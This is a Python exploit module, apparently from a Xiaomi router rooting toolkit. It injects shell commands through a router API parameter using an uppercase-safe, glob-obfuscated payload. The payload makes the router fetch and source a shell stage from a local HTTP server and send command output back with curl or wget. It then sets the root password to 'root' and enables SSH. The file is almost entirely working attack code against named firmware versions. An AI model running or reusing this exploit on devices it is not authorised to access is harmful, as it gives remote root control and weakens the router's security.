#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
connect8: command injection via API/device_security/local_access/set_global_enable

The handler reads the whole parameter table at once (bypassing the usual
hackCheck / macaddr validation), upper-cases the "mac" parameter and
interpolates it unescaped into a root-level

    os.execute("milog.sh -m '<mac>'")

Pulling the trigger therefore ends up as "curl <our stage> | . /proc/self/fd/0",
i.e. our shell stage is sourced straight from the pipe -- nothing is written to
the router's disk.

Constraints imposed by the uppercasing:
  * ';' and '&' are eaten by urldecode_params -> use '|' and newlines
  * the whole payload is upper-cased -> it must not contain functional
    lowercase characters (hence the glob tricks below: "$C/????" resolves to
    /usr/bin/curl and "/[!0-9].../[!0-9].../??/0" resolves to /proc/self/fd/0)

Known affected firmware (static census of 60 official ROMs):
    RN02 1.0.64 (BE6500), RN01 1.0.74, RN04 1.0.94,
    RP01 1.0.67, RP02 1.0.46, RP03 1.0.63, RP04 1.0.89, RP09 1.0.44,
    RD01 1.0.52, RD02 1.0.39, RD03V2 2.0.12, RD08 1.1.96

Acknowledgements:
    leafnsand/xiaomi-rp01-root  - vulnerability research + firmware census
    kortin99/miwifi-ssh-unlock  - reference implementation (payload shape)
"""

import http.server
import socket
import sys
import threading
import time
import urllib.parse

import xmir_base
from gateway import *

API = 'API/device_security/local_access/set_global_enable'


class StageServer:
    """Tiny HTTP server: /S serves the stage, /R collects its output."""

    def __init__(self):
        self.stage = b''
        self.outputs = []
        self.fetched = threading.Event()
        self.reported = threading.Event()
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                if self.path.startswith('/S'):
                    outer.fetched.set()
                    body = outer.stage
                    self.send_response(200)
                    self.send_header('Content-Type', 'text/x-sh')
                    self.send_header('Content-Length', str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                else:
                    self.send_error(404)

            def do_POST(self):
                if self.path.startswith('/R'):
                    n = int(self.headers.get('Content-Length', 0) or 0)
                    outer.outputs.append(self.rfile.read(n).decode('utf-8', 'replace'))
                    outer.reported.set()
                    self.send_response(200)
                    self.send_header('Content-Length', '2')
                    self.end_headers()
                    self.wfile.write(b'ok')
                else:
                    self.send_error(404)

        self.srv = http.server.ThreadingHTTPServer(('0.0.0.0', 0), Handler)
        self.port = self.srv.server_address[1]
        threading.Thread(target = self.srv.serve_forever, daemon = True).start()

    def close(self):
        try:
            self.srv.shutdown()
            self.srv.server_close()
        except Exception:
            pass


def guess_lhost(router_ip):
    """Local address the router will see us as."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((router_ip, 80))
        return s.getsockname()[0]
    finally:
        s.close()


def build_payload(lhost, port):
    """Uppercase-safe payload; every separator is percent-encoded."""
    lines = [
        "x' #",
        "A=${PATH#*:}",
        "C=${A%%:*}",
        "$C/???? HTTP://{}:{}/S| . /[!0-9][!0-9][!0-9][!0-9]"
        "/[!0-9][!0-9][!0-9][!0-9]/??/0 #".format(lhost, port),
    ]
    return "mac=" + urllib.parse.quote("\n".join(lines), safe = "") + "&enable=1"


def build_stage(cmd, lhost, port, timeout = 20):
    """Stage script: run cmd, post its output back to us."""
    report = f'http://{lhost}:{port}/R'
    return (
        '#!/bin/sh\n'
        'OUT=/tmp/.xq8_out\n'
        '{\n' + cmd + '\n} > "$OUT" 2>&1\n'
        f'curl -s -m {timeout} --data-binary @"$OUT" {report} >/dev/null 2>&1 || '
        f'wget -q -O /dev/null --post-file="$OUT" {report} 2>/dev/null\n'
        'rm -f "$OUT"\n'
    ).encode()


web_password = True
if len(sys.argv) > 1 and sys.argv[0].endswith('connect8.py'):
    if sys.argv[1]:
        web_password = sys.argv[1]

try:
    gw = inited_gw
except NameError:
    gw = create_gateway(die_if_sshOk = False, web_login = web_password)

LHOST = guess_lhost(gw.ip_addr)
SRV = StageServer()
print(f'stage server: http://{LHOST}:{SRV.port}/S')


def exec_cmd(cmd, timeout = 20):
    """Run a shell command as root on the router, return its output."""
    SRV.stage = build_stage(cmd, LHOST, SRV.port, timeout)
    SRV.outputs.clear()
    SRV.fetched.clear()
    SRV.reported.clear()
    try:
        gw.api_request(API, build_payload(LHOST, SRV.port), post = 'x-www-form', timeout = 10)
    except Exception:
        pass  # the HTTP answer is irrelevant, the stage callback is what counts
    if not SRV.fetched.wait(20):
        SRV.close()
        raise ExploitNotWorked(
            'Exploit "device_security/set_global_enable" not working!!! '
            f'The router never fetched http://{LHOST}:{SRV.port}/S '
            '(check LAN reachability / firewall).')
    SRV.reported.wait(10)
    return '\n'.join(SRV.outputs)


# --- probe: does the chain work? ------------------------------------------
res = exec_cmd('id 2>&1; nvram get model 2>&1')
if 'uid=0(root)' not in res:
    SRV.close()
    raise ExploitNotWorked(
        'Exploit "device_security/set_global_enable" not working!!! '
        f'The stage was fetched but did not return root: {res[:120]!r}')

print('Exploit "device_security/set_global_enable" detected!')

# --- install SSH (same steps the other connectN modules use) ----------------
exec_cmd(r"sed -i 's/release/XXXXXX/g' /etc/init.d/dropbear")
exec_cmd(r"nvram set ssh_en=1 ; nvram set boot_wait=on ; nvram set bootdelay=3 ; nvram commit")
exec_cmd(r"echo -e 'root\nroot' > /tmp/psw.txt ; passwd root < /tmp/psw.txt")
exec_cmd(r"/etc/init.d/dropbear enable")

print('Run SSH server on port 22 ...')
exec_cmd(r"/etc/init.d/dropbear restart")
exec_cmd(r"logger -t XMiR ___completed___")

SRV.close()

time.sleep(0.5)

gw.post_connect(exec_cmd)
